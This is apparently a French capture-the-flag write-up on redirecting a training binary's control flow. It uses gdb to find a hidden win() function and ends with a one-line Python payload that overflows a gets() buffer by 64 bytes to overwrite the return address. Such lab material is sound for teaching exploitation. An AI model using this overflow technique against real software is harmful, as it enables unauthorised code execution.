# ex03 - Détournement du flux de code

## Objectif du défi
L'objectif de ce défi est de modifier le flux de contrôle du programme afin qu'il appelle la fonction `win()` et affiche :
```
code flow successfully changed
```

## Reconnaissance

Tout d'abord, nous inspectons le fichier binaire :

```bash
file bin
strings bin
```

Nous voyons le message « code flow successfully changed » à l'intérieur du fichier binaire, ce qui suggère l'existence d'une fonction win() cachée.

## Désassemblage

À l'aide de gdb :

```bash
gdb bin
(gdb) break main
(gdb) run
(gdb) disassemble main
```

Nous trouvons l'adresse de la fonction `win()` (par exemple) :
```
0x08048424 <win>
```

## Développement de l'exploit

Nous savons que le fichier binaire utilise `gets()`, qui est vulnérable aux débordements de tampon.  
En analysant la disposition de la pile, nous constatons que le décalage de l'adresse de retour est de **64 octets**.

Nous pouvons écraser l'adresse de retour avec l'adresse de `win()`.


### Comment ça marche
- **`OFFSET`** est la distance par rapport à l'adresse de retour enregistrée.
- **`WIN`** est l'adresse de la fonction cachée.
- Nous envoyons une charge utile spécialement conçue pour remplacer l'adresse de retour par l'adresse `win()`.

## Exécution

```bash
python -c "print 'A' * 64 + '\x24\x84\x04\x08'" | ./bin
```

En cas de succès, vous verrez s'afficher :
```
code flow successfully changed
```
